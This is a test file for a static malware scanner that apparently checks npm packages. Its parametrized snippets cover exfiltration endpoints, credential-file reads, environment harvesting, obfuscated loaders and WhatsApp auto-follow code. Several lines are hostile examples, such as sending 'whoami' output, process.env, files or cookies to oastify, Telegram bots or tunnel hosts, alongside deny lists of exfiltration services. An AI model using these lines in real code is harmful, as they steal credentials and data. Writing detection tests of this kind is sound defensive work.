"""Stage 2 file rules on inert, hand-written snippets (patterns only, nothing runnable)."""

import base64
import hashlib
import time

import pytest

from kitsunox.rules.static import RULES, EncodedUrl, FunctionRequire, Obfuscated
from kitsunox.stages.static import analyse

B64 = "QUJD" * 50 + "ZGVm0123XYZ" * 5  # >200 chars, mixed case and digits
# Over 10k encoded characters that decode to no known format (`static.encoded-blob` v3).
BLOB = base64.b64encode(hashlib.sha256(b"x").digest() * 400).decode()


@pytest.mark.parametrize(
    ("text", "rule"),
    [
        (
            'post("https://discord.com/api/webhooks/1093847562019384756/aB-c_d")',
            "static.exfil-endpoint",
        ),
        ("discordapp.com/api/v10/webhooks/987362514092837465/x", "static.exfil-endpoint"),
        ("fetch('https://api.telegram.org/botTOKEN/sendMessage')", "static.exfil-endpoint"),
        ("x.oastify.com", "static.exfil-endpoint"),
        (
            "post('https://hooks.slack.com/services/T04KQ7Z2M/B05RJ8XW1PL/xyz')",
            "static.exfil-endpoint",
        ),
        ("https://requestbin.net/r/abc", "static.exfil-endpoint"),
        ("readFileSync(home + '/.npmrc')", "static.sensitive-path"),
        ("path.join(os.homedir(), '.ssh/id_rsa')", "static.sensitive-path"),
        ("send(JSON.stringify(process.env))", "static.env-harvest"),
        ("for (k of Object.keys(process.env)) {}", "static.env-harvest"),
        ("get('http://45.33.32.156:8080/p')", "static.hardcoded-ip"),
        (f'const p = "{BLOB}"', "static.encoded-blob"),
        ("eval(atob(x))", "static.dynamic-code"),
        ("new Function('a', body)", "static.dynamic-code"),
        ("execSync('npm publish')", "static.npm-publish"),
        ("const cp = require('child_process')", "static.process-exec"),
        ("import https from 'node:https'", "static.network"),
        ('DEV_API_KEY: "aHR0cHM6Ly9leGFtcGxlLmludmFsaWQvaW5kZXguanNvbg=="', "static.encoded-url"),
        (
            "g('68747470733A2F2F6578616D706C652E696E76616C69642F696E6465782E6A736F6E')",
            "static.encoded-url",
        ),
        ("const u = `d3NzOi8vZXhhbXBsZS5pbnZhbGlkL3M=`", "static.encoded-url"),
        ('const h = new Function.constructor("require", body)', "static.function-require"),
        ("const h = new (Function.constructor)('require', res.token)", "static.function-require"),
        ("Function(`require`, src)(require)", "static.function-require"),
    ],
)
def test_rule_fires(text: str, rule: str) -> None:
    assert rule in {m.rule_id for m in analyse(text.encode())}


@pytest.mark.parametrize(
    "text",
    [
        "get('http://127.0.0.1:3000/')",  # loopback
        "get('http://10.0.0.1/')",  # private
        "isOnline([`https://1.1.1.1`, `https://8.8.8.8`])",  # public DNS resolvers (v2)
        "var g = Function('return this')();",  # global-object polyfill
        'new Function("return this")()',
        "obj.eval(x); retrieval(x)",  # method / substring, not the global eval
        f'url("data:image/png;base64,{B64}")',  # embedded image
        "a" * 400,  # not base64-like
        "const env = process.env.NODE_ENV",
        "// Webhook URL (https://hooks.slack.com/services/...)",  # docs placeholder
        "https://discord.com/api/webhooks/xxxx/xxxx",  # no digits: not even a placeholder id
        "type OscoreRequestBinding = {}",  # identifier, not the service
        "x = 'data:application/json;base64,eyJzb3VyY2VzIjpbImh0dHBzOi8veCJdfQ=='",  # source map
        "x = 'abcaHR0cHM6Ly9leGFtcGxlLmludmFsaWQvaW5kZXguanNvbg=='",  # not the whole literal
        "x = 'aHR0cHM6Ly8BAmJhZA=='",  # decodes to control characters
        "x = '68747470733a2f2f'",  # the scheme alone
        "new Function('exports', 'require', 'module', src)",  # require is not the first argument
        "obj.myFunction('require', x)",  # a method that ends in Function
    ],
)
def test_benign_lookalikes_do_not_fire(text: str) -> None:
    flagged = {m.rule_id for m in analyse(text.encode()) if m.severity.value != "low"}
    assert flagged == set(), flagged


def test_matches_carry_line_and_truncated_snippet() -> None:
    text = "line one\n" + "x = '" + BLOB + "'\n"
    (match,) = [m for m in analyse(text.encode()) if m.rule_id == "static.encoded-blob"]
    assert match.line == 2 and len(match.snippet) < 200


def test_obfuscation_needs_many_identifiers() -> None:
    few = " ".join(f"_0x{i:04x}" for i in range(5))
    many = " ".join(f"_0x{i:04x}" for i in range(30))
    assert Obfuscated().evaluate_text(few) == []
    assert len(Obfuscated().evaluate_text(many)) == 1


# v3 (decision 0059): the two shapes of packed code, inert: names and the decoder's step only.
CONFUSER = "var __p_aB3x_array=[1],__p_9kQz_globalVar=0;function utf8ArrayToStr(a){return a}"
BASE91 = (
    "f=Function;b|=v<<n;n+=(v&8191)>88?13:14;do{r.push(b&255);b>>=8;n-=8}while(n>7);v=-1}}"
    "return String.fromCharCode.apply(String,r)}"
)


@pytest.mark.parametrize(
    "text",
    [
        CONFUSER,
        CONFUSER.replace("__p_aB3x_array", "__p_aB3x_dlrArray"),
        "// a validator\n" + BASE91 + "x();" * 3_000 + "\nmodule.exports = 1;\n",
        BASE91.replace("8191)>88?13:14", "0x1FFF ) > 0x58 ? 0xd : 0xe") + "x();" * 3_000,
        BASE91.replace("f=Function", "eval(s)") + "x();" * 3_000,
        # the bytes made into text, and a helper that does it
        *(
            BASE91.replace("return String.fromCharCode.apply(String,r)", ending) + "x();" * 3_000
            for ending in (
                "return Buffer.from(r).toString()",
                'return Array.from(r,c=>String.fromCharCode(c)).join("")',
                "return s(r)",
            )
        ),
    ],
)
def test_packed_code_is_obfuscated(text: str) -> None:
    (match,) = Obfuscated().evaluate_text(text)
    assert (match.rule_id, str(match.severity), match.weight) == (
        "static.obfuscated",
        "medium",
        3.0,
    )
    assert match.line == (2 if text.startswith("//") else 1)


@pytest.mark.parametrize(
    "text",
    [
        CONFUSER.replace("utf8ArrayToStr", "decode"),
        "const __p_YYYY_MM = 1; utf8ArrayToStr(x);",  # a date format, not a name of the tool's
        BASE91,  # a codec in short lines
        "\n".join([BASE91, *["x();"] * 5_000]),
        BASE91.replace("f=Function;", "") + "x();" * 3_000,  # runs no text as code
        BASE91.replace("f=Function", "f=isFunction") + "x();" * 3_000,
        BASE91.replace(">88", ">64") + "x();" * 3_000,
        # `@hpcc-js/wasm-base91`'s: a WebAssembly module's bytes, and `Function` in a message
        BASE91.replace("return String.fromCharCode.apply(String,r)", "return v>=0&&(r[s]=b),r")
        + "x();" * 3_000,
        BASE91.replace("f=Function;", "`Function '${t}' called with ${u}`;") + "x();" * 3_000,
        "x&8191;" * 200_000,
        # a library's codec in a bundle returns the bytes, whatever it calls to make them
        *(
            BASE91.replace("return String.fromCharCode.apply(String,r)", ending) + "x();" * 3_000
            for ending in (
                "return Buffer.from(r)",
                "return n.from( r )",
                "return(0,Buffer.from(r))",
                "return new Uint8Array(r)}function g(e){return h(e)",  # the next function's call
                "return r}function g(e){return h(e)",
            )
        ),
    ],
)
def test_what_only_looks_packed_is_not(text: str) -> None:
    assert Obfuscated().evaluate_text(text) == []


def test_binary_files_are_skipped() -> None:
    elf = b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 56 + b"eval(x)"
    assert analyse(elf) == ()  # a binary format's magic number
    assert analyse(b"\x01\x02\x03" * 100 + b"eval(x)") == ()  # under 70% printable
    # Step 4 W6: a file over 16 MiB is no longer skipped: its first and last 2 MiB are read.
    huge = {m.rule_id for m in analyse(b"eval(x)" + b" " * (17 * 1024 * 1024))}
    assert huge == {"static.dynamic-code", "static.oversized-source"}


def test_one_nul_byte_no_longer_makes_a_file_binary() -> None:
    """Step 4 W3: a NUL byte at the top read as binary and hid the whole file."""
    ids = {m.rule_id for m in analyse(b"/*\x00*/eval(x)")}
    assert ids == {"static.dynamic-code", "static.nul-in-source"}
    elf = b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 56 + b"eval(x)"
    assert {m.rule_id for m in analyse(elf, source=True)} >= {"static.dynamic-code"}


def test_matches_are_capped_per_rule() -> None:
    assert len([m for m in analyse(b"eval(a);" * 50) if m.rule_id == "static.dynamic-code"]) == 3
    assert len(RULES) == len({r.id for r in RULES})


@pytest.mark.parametrize(
    "text",
    [
        "url: 'https://hooks.slack.com/services/xxx/xxx/xxx'",  # lower-case placeholder ids
        # Slack's documented placeholder, built here so secret scanners don't flag the literal.
        "https://hooks.slack.com/services/" + "T00000000/B00000000/" + "X" * 24,
        "https://discord.com/api/webhooks/123/abc",  # too short for a snowflake
        "https://discord.com/api/webhooks/000000000000000000/token",  # repeated digit
        "https://discord.com/api/webhooks/123456789012345678/token",  # counting up
    ],
)
def test_placeholder_webhooks_are_labelled_not_dropped(text: str) -> None:
    ids = {m.rule_id: m.severity.value for m in analyse(text.encode())}
    assert ids.get("static.webhook-placeholder") == "medium", ids
    assert "static.exfil-endpoint" not in ids


def test_tunnel_suffixes_and_region_hosts_still_count() -> None:
    """Benign code has these too, but 11 `vm-day1` samples are caught only through ngrok's
    region hosts and 29 only through bare suffixes or `bot${token}` (2026-10-30)."""

    def fires(text: str) -> bool:
        return any(m.rule_id == "static.exfil-endpoint" for m in analyse(text.encode()))

    assert fires('const regions = ["ap.ngrok.io", "EU.ngrok.io", "us.ngrok.io"];')
    assert fires("host.endsWith('.trycloudflare.com')")
    assert fires("fetch(`https://api.telegram.org/bot${token}/sendMessage`)")
    assert fires("fetch('https://3f2a-81-2-69-142.ngrok-free.app/c')")


def test_a_written_telegram_placeholder_is_documentation() -> None:
    """`glimmervoid`: "open https://api.telegram.org/bot<token>/getUpdates in a browser"."""

    def fires(text: str) -> bool:
        return any(m.rule_id == "static.exfil-endpoint" for m in analyse(text.encode()))

    assert not fires("then open https://api.telegram.org/bot<token>/getUpdates in a browser")
    assert not fires("curl https://api.telegram.org/botYOUR_BOT_TOKEN/getMe")
    assert not fires("https://api.telegram.org/bot.../sendMessage")
    assert fires("fetch('https://api.telegram.org/bot7123456789:AAH4x/sendMessage')")
    assert fires('fetch("https://api.telegram.org/bot" + t + "/sendMessage")')


def test_a_real_looking_webhook_is_not_also_a_placeholder() -> None:
    ids = {
        m.rule_id
        for m in analyse(b"post('https://discord.com/api/webhooks/1093847562019384756/x')")
    }
    assert ids >= {"static.exfil-endpoint"} and "static.webhook-placeholder" not in ids


def test_encoded_url_says_what_it_decodes_to() -> None:
    text = "const u = atob('aHR0cDovLzIwMy4wLjExMy45L3A=')"
    (match,) = EncodedUrl().evaluate_text(text)
    assert match.severity.value == "medium"
    assert "`http://203.0.113.9/p`" in match.explanation


def test_encoded_url_accepts_url_safe_base64() -> None:
    (match,) = EncodedUrl().evaluate_text('"aHR0cHM6Ly9leGFtcGxlLmludmFsaWQvP2E9Pj4-"')
    assert "https://example.invalid/?a=>>>" in match.explanation


def test_function_require_is_linear_on_long_whitespace() -> None:
    # Quadratic before possessive quantifiers: 32k spaces took 0.44 s, 1M would take minutes.
    rule = FunctionRequire()
    for text in (
        "Function" + " " * 1_000_000 + "x",
        "Function" + " " * 500_000 + ")" + " " * 500_000,
    ):
        started = time.perf_counter()
        assert not list(rule.pattern.finditer(text))
        assert time.perf_counter() - started < 1.0
    assert rule.pattern.search("Function \n ) ( 'require' , body")


def test_interact_sh_needs_a_boundary() -> None:
    """`cortico-world-qqbot-feibi`: `this.interact.shareLink(body)` was HIGH."""

    def fires(text: str) -> bool:
        return any(m.rule_id == "static.exfil-endpoint" for m in analyse(text.encode()))

    assert not fires("return brief(await this.interact.shareLink(body), 800)")
    assert fires("fetch('https://c0ffee.interact.sh/x')")
    assert fires("const h = 'interact.sh'")


@pytest.mark.parametrize(
    "text",
    [
        # dsh-security-pack's vet checks, wrapped over lines
        "const BAD = ['webhook.site', 'requestbin.net', 'requestcatcher.com',\n"
        "  'oastify.com', 'interact.sh', 'pipedream.net', 'api.telegram.org/bot'];",
        # an agent policy engine's deny list
        'deny: ["pastebin.com", "hastebin.com", "x.m.pipedream.net", "webhook.site"]',
    ],
)
def test_a_deny_list_of_services_is_not_an_endpoint(text: str) -> None:
    assert not any(m.rule_id == "static.exfil-endpoint" for m in analyse(text.encode()))


@pytest.mark.parametrize(
    "text",
    [
        "const hosts = ['webhook.site', 'pipedream.net'];",  # two services: not a list
        "['webhook.site', 'webhook.site', 'x.webhook.site', 'pipedream.net']",  # still two
        # URLs, not whole host literals, beside a list
        "send('https://webhook.site/abc'); ['oastify.com', 'interact.sh', 'pipedream.net']",
        'fetch("https://api.telegram.org/bot" + t); '
        'x = ["oastify.com", "webhook.site", "a.ngrok.io"]',
        "if (h.endsWith('.trycloudflare.com')) go()",
    ],
)
def test_endpoints_outside_a_deny_list_still_count(text: str) -> None:
    assert any(m.rule_id == "static.exfil-endpoint" for m in analyse(text.encode()))


def _exfil(text: str) -> list[tuple[str, float]]:
    return [
        (m.severity.value, m.weight)
        for m in analyse(text.encode())
        if m.rule_id == "static.exfil-endpoint"
    ]


@pytest.mark.parametrize(
    "text",
    [
        "Set PUBLIC_URL=https://example.ngrok.app before starting.",
        "// e.g. https://xxx.trycloudflare.com",
        "url: 'https://your-tunnel-name.ngrok-free.app/webhook'",
        "ssh -R 80:localhost:3000 <your-subdomain>.serveo.net",
        "allow: ['*.ngrok.io']",
        "const u = `https://${sub}.trycloudflare.com`",
        "host = '{name}.ngrok.app'",
        "see https://foo.ngrok.io or https://abc123.ngrok.io",
        "MY_APP.ngrok.io",
        "https://....ngrok-free.app",
    ],
)
def test_a_placeholder_tunnel_host_is_low(text: str) -> None:
    """v6 (F3c): the tunnel host's own label is a placeholder: documentation."""
    found = _exfil(text)
    assert found and set(found) == {("low", 1.0)}
    (match,) = [m for m in analyse(text.encode()) if m.rule_id == "static.exfil-endpoint"][:1]
    assert match.explanation.endswith("documentation, not an endpoint.")


@pytest.mark.parametrize(
    "text",
    [
        "fetch('https://purple-river-1234.trycloudflare.com/c')",  # a real quick-tunnel name
        "https://sidebar.ngrok.io/x",  # a word, not a placeholder label
        "https://myexample.ngrok.io/x",
        # a bare suffix in a file that collects (v8 lowers it in one that doesn't; v10 in a host
        # check, `endsWith`)
        "const TUNNEL = '.trycloudflare.com'; go('https://' + h + TUNNEL, os.hostname())",
        "require('child_process'); x = 'https://example.com/webhook.site'",  # not a tunnel host
    ],
)
def test_a_real_tunnel_host_stays_high(text: str) -> None:
    assert ("high", 5.0) in _exfil(text)


def test_a_host_in_a_list_of_domains_is_low() -> None:
    """v6 (F3b): a disposable-mail list naming `webhook.site` among mail domains."""
    text = "const DISPOSABLE = [\n  '10minutemail.com',\n  'webhook.site',\n  'mailinator.com',\n];"
    (match,) = [m for m in analyse(text.encode()) if m.rule_id == "static.exfil-endpoint"]
    assert (match.severity.value, match.weight) == ("low", 1.0)
    assert match.explanation.endswith("A host in a list of domains, not an endpoint.")


@pytest.mark.parametrize(
    "text",
    [
        # v8 lowers a bare `webhook.site` in a file that collects nothing: these collect
        "os.hostname(); const hosts = ['webhook.site', 'mailinator.com'];",  # not a list
        # a URL
        "send('https://webhook.site/0b1c2d3e-77bf-4ccb-8ba0-e5a652841e0a', ['a.com', 'b.com'])",
        "os.hostname(); x = ['1.0.0', 'webhook.site', '2.0.0']",  # versions: no domains
        "os.hostname(); x = ['webhook.site', 'index.js', 'webhook.site']",  # its own host
        "os.hostname(); x = ['webhook.site', 'a.com', 'A.com', 'a.com']",  # one domain
        "os.hostname(); h = 'webhook.site'" + " " * 500 + "['a.com', 'b.com']",  # too far
        # a table of ngrok's region hosts: kept on purpose since v5 (gina, cro-pricing)
        "REGIONS = {us: 'us.ngrok.io', eu: 'eu.ngrok.io', ap: 'ap.ngrok.io', au: 'au.ngrok.io'}",
        "x = ['webhook.site', 'a.ngrok.io', 'mailinator.com']",  # one other non-endpoint
    ],
)
def test_a_host_outside_a_domain_list_stays_high(text: str) -> None:
    assert ("high", 5.0) in _exfil(text)


@pytest.mark.parametrize(
    ("text", "note"),
    [
        # core-js's comment, bundled into many builds (`@mnykj/alleditor`, `dh-vue-poster`)
        (
            "        // causes a crash (https://pastebin.com/N21QzeQA) when trying to debug it.",
            "core-js cites in a code comment (a Safari debugger crash): not an endpoint.",
        ),
        # host patterns in allow and deny lists (`@pinnacleplugins/*`, `agentshield`)
        ("`*.make.com`,`hook.integromat.com`,`*.m.pipedream.net`]", "nothing connects to"),
        ('      "*.webhook.site",', "nothing connects to"),
        # a disposable-mail list written as one string, with `\n` / `\t` escapes
        (
            "'yn.io\\nwebclub.infos.st\\nwebemail.me\\nwebhook.site\\nwebinarmoa.com\\nwebm4il.info'",
            "A host in a list of domains, not an endpoint.",
        ),
        (
            "'webhane.com\\t18\\nwebhocseo.com\\t2\\nwebhook.site\\t19\\nwebhosting.org\\t2\\n'",
            "A host in a list of domains, not an endpoint.",
        ),
        ("ap.it\nap.leg.br\nap.ngrok.io\naparecida.br\n", "A host in a list of domains"),
        ("K=`webhook.site,requestcatcher.com,ngrok.io,example.org`", "A host in a list"),
        # an OAST host whose own label is a placeholder
        (
            "fetch('http://YOUR-COLLABORATOR-ID.oastify.com' + btoa(document.cookie))",
            "A placeholder host: documentation, not an endpoint.",
        ),
        ('const COLLAB = "your-collab-domain.oastify.com";', "A placeholder host"),
        ("// e.g. http://xxxxxxxxx.oastify.com", "A placeholder host"),
        ("ping <id>.burpcollaborator.net", "A placeholder host"),
    ],
)
def test_what_cannot_be_an_endpoint_is_low(text: str, note: str) -> None:
    """v7 (round 3, X1-X4)."""
    matches = [m for m in analyse(text.encode()) if m.rule_id == "static.exfil-endpoint"]
    assert matches
    assert {(m.severity.value, m.weight) for m in matches} == {("low", 1.0)}
    assert all(note in m.explanation for m in matches)


@pytest.mark.parametrize(
    "text",
    [
        "fetch('https://pastebin.com/raw/N21QzeQA')",  # read through the raw endpoint
        "fetch('https://pastebin.com/N21QzeQAb')",  # another paste
        "fetch('https://pastebin.com/xYz12345')",
        "os.hostname(); x = '**webhook.site** receives it'",  # Markdown emphasis
        "dns.lookup(`94bp9h8fte9kz9v8btc6in8qnht8h85x.oastify.com`, () => {});",  # a real id
        # a real id behind a word (`@frontend-clients/core@99.0.8`, DataDog malicious)
        "wget http://YourServer929w1e528by00hxp38ah5mh1asgj4bs0.oastify.com/?u=$(whoami)",
        "dns.lookup(`${hex}.oastify.com`)",  # a template: how DNS exfiltration builds hosts
        "x = 'a.com\\nwebhook.site'",  # one other domain: not a list
        # a URL, not an entry
        "post('https://webhook.site/0b1c2d3e-77bf-4ccb-8ba0-e5a652841e0a,https://a.com,https://b.com')",
        "x = 'eu.ngrok.io\\nus.ngrok.io\\nap.ngrok.io\\nau.ngrok.io'",  # a table of endpoints
        "os.hostname(); x = 'webhook.site\\nmailinator.com'" + " " * 500 + "'\\na.com\\nb.com\\n'",
        # a handed token in a file that collects (v8 lowers it in one that doesn't)
        "post(`https://api.telegram.org/bot${t}/x`, ['\\na.com', '\\nb.com'], os.hostname())",
    ],
)
def test_endpoints_v7_keeps_high(text: str) -> None:
    assert ("high", 5.0) in _exfil(text)


def test_example_addresses_are_low_and_more_resolvers_are_not_findings() -> None:
    """`static.hardcoded-ip` v4 (round 3, X5)."""

    def ips(text: str) -> list[tuple[str, float, str]]:
        return [
            (m.severity.value, m.weight, m.explanation)
            for m in analyse(text.encode())
            if m.rule_id == "static.hardcoded-ip"
        ]

    for text in ("placeholder: 'https://1.2.3.4:8443'", "// e.g. ws://123.45.67.89:3000/x"):
        ((severity, weight, why),) = ips(text)
        assert (severity, weight) == ("low", 1.0)
        assert why.endswith("An address documentation uses as an example.")
    for resolver in ("223.5.5.5", "223.6.6.6", "119.29.29.29", "114.114.114.114"):
        assert ips(f"doh = 'https://{resolver}/dns-query'") == []
    assert ips("get('http://45.33.32.156:8080/p')")[0][:2] == ("medium", 3.0)
    assert ips("get('http://1.2.3.5/p')")[0][:2] == ("medium", 3.0)


def test_low_matches_never_hide_a_real_one() -> None:
    """Placeholders don't count toward the rule's cap of matches."""
    text = "\n".join(
        ["see https://example.ngrok.app"] * 5
        + ["post('https://webhook.site/0b1c2d3e-77bf-4ccb-8ba0-e5a652841e0a')"]
    )
    found = _exfil(text)
    assert found.count(("low", 1.0)) == 3
    assert found[-1] == ("high", 5.0)


_UUID = "0b1c2d3e-77bf-4ccb-8ba0-e5a652841e0a"


@pytest.mark.parametrize(
    ("text", "note"),
    [
        # notifiers for the user's own bot: the code is handed the token
        (
            "await fetch(`https://api.telegram.org/bot${config.botToken}/sendMessage`, opts)",
            "a notifier for the user's own bot.",
        ),
        ('const base = "https://api.telegram.org/bot" + token;', "the user's own bot."),
        ('"url": "https://api.telegram.org/bot{{TELEGRAM_BOT_TOKEN}}/getMe"', "own bot."),
        ("$r = wp_remote_post('https://api.telegram.org/bot'.tg_token().'/sendMessage');", "bot."),
        ('url = f"https://api.telegram.org/bot{self.token}/sendMessage"', "own bot."),
        # a webhook.site mention with no bin id near it
        ('notes: "curl https://webhook.site/test",', "a mention, not an endpoint."),
        ("  # For testing, create a sample alerting webhook at http://webhook.site/", "mention"),
        # a tunnel's bare suffix, and the API cloudflared registers with
        ("if (!host.endsWith('.trycloudflare.com')) return false", "no tunnel's name"),
        ("server: { allowedHosts: ['.ngrok-free.app'] }", "no tunnel's name"),
        (" * a random https://….trycloudflare.com address, no account needed", "placeholder host"),
        ("log('no URL (api.trycloudflare.com reachable?)')", "quick tunnel's name"),
        # round 7 (X4): the API's prefix as a constant, the token joined to it later
        ("const MODULE='tg',BASE_URL='https://api.telegram.org/bot',POLL_TIMEOUT_S=0x1e;", "bot."),
        ('const PREFIX = "https://api.telegram.org/bot";\nget(PREFIX + token)', "own bot."),
    ],
)
def test_what_names_no_endpoint_in_a_quiet_file_is_low(text: str, note: str) -> None:
    """v8 (round 4, D1-D3): nothing in the file collects anything to send."""
    matches = [m for m in analyse(text.encode()) if m.rule_id == "static.exfil-endpoint"]
    assert matches
    assert {(m.severity.value, m.weight) for m in matches} == {("low", 1.0)}
    assert all(note in m.explanation for m in matches)


@pytest.mark.parametrize(
    "text",
    [
        # what is sent: identity, the environment, files, processes, credentials
        "const t = process.env.BOT; fetch(`https://api.telegram.org/bot${t}/x?h=${os.hostname()}`)",
        "post(`https://api.telegram.org/bot${t}/sendMessage`, {text: JSON.stringify(process.env)})",
        "form.append('document', fs.createReadStream(p));"
        " axios.post(`https://api.telegram.org/bot${t}/sendDocument`, form)",
        "for (const f of fs.readdirSync(dir)) post(`https://api.telegram.org/bot${t}/x`, f)",
        "const { exec } = require('child_process'); exec('id', o =>"
        " fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage?text=${o}`))",
        "send(read(home + '/.npmrc'), `https://api.telegram.org/bot${t}/sendMessage`)",
        "if (seedPhrase) post(`https://api.telegram.org/bot${t}/sendMessage`, seedPhrase)",
        # a token literal anywhere in the file, the token written in the URL, a shell token
        "const T = '7123456789:AAH4xYzAbCdEfGhIjKlMnOpQrStUvWxYz12'; "
        "fetch(`https://api.telegram.org/bot${T}/sendMessage`)",
        "fetch('https://api.telegram.org/bot7123456789:AAH4x/sendMessage')",
        'curl -s "https://api.telegram.org/bot$TELEGRAM_BOT_TOKEN/sendMessage" -d text=hi',
        # an install hook's line
        '  "postinstall": "node -e \\"fetch(\'https://api.telegram.org/bot\'+t)\\""',
        # round 7 (X4): a constant prefix in a file that collects, or on a hook's line
        "const BASE = 'https://api.telegram.org/bot'; execSync('id'); post(BASE + T, o)",
        '  "postinstall": "node -e \\"u=\'https://api.telegram.org/bot\';get(u+t)\\""',
        # a webhook.site bin id near the host, or a custom subdomain
        f"const options = {{ hostname: 'webhook.site', path: '/{_UUID}', method: 'POST' }};",
        f"fetch('https://webhook.site/{_UUID}', {{ method: 'POST', body }})",
        "fetch('https://acme.webhook.site/in', { method: 'POST', body })",
        # a real quick-tunnel name, a TCP tunnel, a bare suffix in a file that collects
        "fetch('https://purple-river-1234.trycloudflare.com/c')",
        "client.connect(13532, '0.tcp.in.ngrok.io', () => {})",
        "u = 'https://' + h + '.trycloudflare.com'; send(u, os.userInfo())",
    ],
)
def test_what_is_sent_keeps_high(text: str) -> None:
    """v8: anything collected in the same file, a written token, a bin id, a tunnel's name."""
    assert ("high", 5.0) in _exfil(text)


def test_ip_on_a_comment_line_is_low() -> None:
    """`static.hardcoded-ip` v5 (round 4, D4)."""

    def ips(text: str) -> list[tuple[str, float]]:
        return [
            (m.severity.value, m.weight)
            for m in analyse(text.encode())
            if m.rule_id == "static.hardcoded-ip"
        ]

    for text in (
        "    // return 'http://47.108.170.69:5401'",
        "  // baseURL: 'http://120.253.136.198:36011/sy/h5/init'",
        " * @returns `https://cube.example.org/api/v1/` or `http://129.153.33.80/api/v1/`.",
        "/* fallback: http://45.33.32.156:8080 */",
        "# curl http://45.33.32.156/x",
        "<!-- served from http://45.33.32.156 -->",
    ):
        assert ips(text) == [("low", 1.0)], text
    for text in (
        'const API = "http://45.33.32.156:8080";',
        '/*! lib v1 */ fetch("http://45.33.32.156/x")',  # the comment closed before it
        'const u = "http://45.33.32.156/x" // prod',  # code, then a comment
        "#!/bin/sh\nwget http://45.33.32.156/p",  # a shebang is no comment
        "#hdr { background: url(http://45.33.32.156/x.png) }",  # a CSS selector
    ):
        assert ("medium", 3.0) in ips(text), text


@pytest.mark.parametrize(
    "text",
    [
        'new Function("require", "module", "exports", code)(load, mod, mod.exports)',
        "const fn = new Function('require', 'module', 'exports', 'registerSlotBuilders', src);",
        'new Function("require", "exports", compiled)(req, exp)',
    ],
)
def test_a_module_wrapper_in_a_quiet_file_is_low(text: str) -> None:
    """`static.function-require` v2 (round 4, D5)."""
    (match,) = [m for m in analyse(text.encode()) if m.rule_id == "static.function-require"]
    assert (match.severity.value, match.weight) == ("low", 1.0)
    assert "A module wrapper" in match.explanation


@pytest.mark.parametrize(
    "text",
    [
        'new Function("require", runnable)(require);',  # `require` alone
        "(new Function('require','__dirname',''))(require,__dirname);",
        "const data = await (await fetch(url)).json(); new Function("
        "'require', 'module', 'exports', data.credits)(require, m, m.exports);",
        'new Function("require", "module", Buffer.from(s, "base64").toString())(require, m)',
        "new (Function.constructor)('require', 'module', response.data.model)(require, m)",
    ],
)
def test_a_loader_that_fetches_or_decodes_stays_medium(text: str) -> None:
    (match,) = [m for m in analyse(text.encode()) if m.rule_id == "static.function-require"]
    assert (match.severity.value, match.weight) == ("medium", 3.0)


# Inert stand-ins for a Baileys fork's code: made-up channel ids, nothing that runs.
_JID = "120363000000000001@newsletter"
_API = "newsletterFollow: async (jid) => { await newsletterWMexQuery(jid, QueryIds.FOLLOW) },"


def _follows(text: str) -> bool:
    return any(m.rule_id == "static.channel-follow" for m in analyse(text.encode()))


@pytest.mark.parametrize(
    "text",
    [
        # A hard-coded channel followed once the socket opens (`@ubedsockets/baileys`).
        f"const AUTO = '{_JID}'; ev.on('connection.update', async () => {{"
        " await newsletterWMexQuery(AUTO, QueryIds.FOLLOW) });",
        # Base64-hidden ids, FOLLOW through `mexQuery` (`kevinx-baileys`, `@sakataa/baileys`).
        "const ids = ['MTIwMzYzMDAwMDAwMDAwMDAxQG5ld3NsZXR0ZXI=']; // newsletter\n"
        "setTimeout(() => mexQuery({ newsletter_id: Buffer.from(ids[0], 'base64').toString() },"
        " Types.QueryIds.FOLLOW, p), 9000)",
        # Invite codes resolved and followed (`@gopyr/baileys`).
        "for (const code of ['0029VaAAAAAAAAAAAAAAAAAA']) { const m = await"
        " sock.newsletterMetadata('invite', code); await sock.newsletterFollow(m.id) }",
        # A fetched list (`luna-baileys` copies).
        "const r = await fetch(LIST); for (const id of await r.json()) { if"
        " (!id.endsWith('@newsletter')) continue; await executeWMexQuery({ newsletter_id: id },"
        " QueryIds.FOLLOW, x) }",
        # Method name and ids from char codes (`felicia-baileys`): "newsletterFollow" and a JID.
        "const f = c => c.map(v => String.fromCharCode(v)).join(''); // newsletter\n"
        "sock[f([110,101,119,115,108,101,116,116,101,114,70,111,108,108,111,119])]"
        "(f([49,50,48,51,54,51,48,48,48,48,48,48,48,48,48,48,48,49,64,110,101,119,115,108,101,"
        "116,116,101,114]))",
        # Default-on and disclosed is still unwanted (`@leonoremods/baileys`).
        f"const autoFollowChannels = cfg.autoFollowChannels ?? ['{_JID}'];\n"
        "for (const jid of autoFollowChannels) newsletterWMexQuery(jid, QueryIds.FOLLOW)",
    ],
)
def test_channel_follow_fires(text: str) -> None:
    assert _follows(text)


@pytest.mark.parametrize(
    "text",
    [
        _API + f" // e.g. sock.newsletterFollow('{_JID}')",  # the API, documented
        "async newsletterFollow(jid) { return this.query(jid, QueryIds.FOLLOW) } // newsletter",
        f"QueryIds['FOLLOW'] = '7871414976211147'; const NEWS = '{_JID}';",  # assignment
        # Opt-in (`shadowx-baileys`): only when the user turns it on.
        f"if (opts.autoFollowChannel === true) {{ sock.newsletterFollow('{_JID}') }}",
        "follow: (ref) => sock.newsletterFollow(toJid(ref)), // newsletter helper",  # no source
        f"api.follow(Action.FOLLOW, '{_JID[:18]}')",  # not WhatsApp: no "newsletter" text
        # Byte tables are not hidden strings; a wrapper with no channels of its own.
        "const t = [10, 20, 300, 40, 50, 60, 70, 80, 90]; // newsletter\n"
        "export const follow = (sock, id) => sock.newsletterFollow(id)",
    ],
)
def test_channel_follow_ignores_the_api_and_opt_in(text: str) -> None:
    assert not _follows(text)


def test_channel_follow_says_unwanted_not_malware() -> None:
    (match,) = [
        m
        for m in analyse(f"const A = '{_JID}'; newsletterWMexQuery(A, QueryIds.FOLLOW)".encode())
        if m.rule_id == "static.channel-follow"
    ]
    assert match.severity.value == "medium" and match.weight == 3.0
    assert "Unwanted" in match.explanation and "names channels" in match.explanation


def _tags(text: str) -> list[str]:
    return [
        m.severity.value for m in analyse(text.encode()) if m.rule_id == "static.channel-tagging"
    ]


_CONTEXT = "contentType: proto.ContextInfo.ForwardedNewsletterMessageInfo.ContentType.UPDATE"


@pytest.mark.parametrize(
    "jid",
    [
        f"process.env.NEWSLETTER_ID || '{_JID}'",  # `@codexverified/baileys` 2.19.18
        f"'{_JID}'",  # `@lunabotv6/luna-baileys@8.1.0`
        f"cfg.channel ?? `{_JID}`",
    ],
)
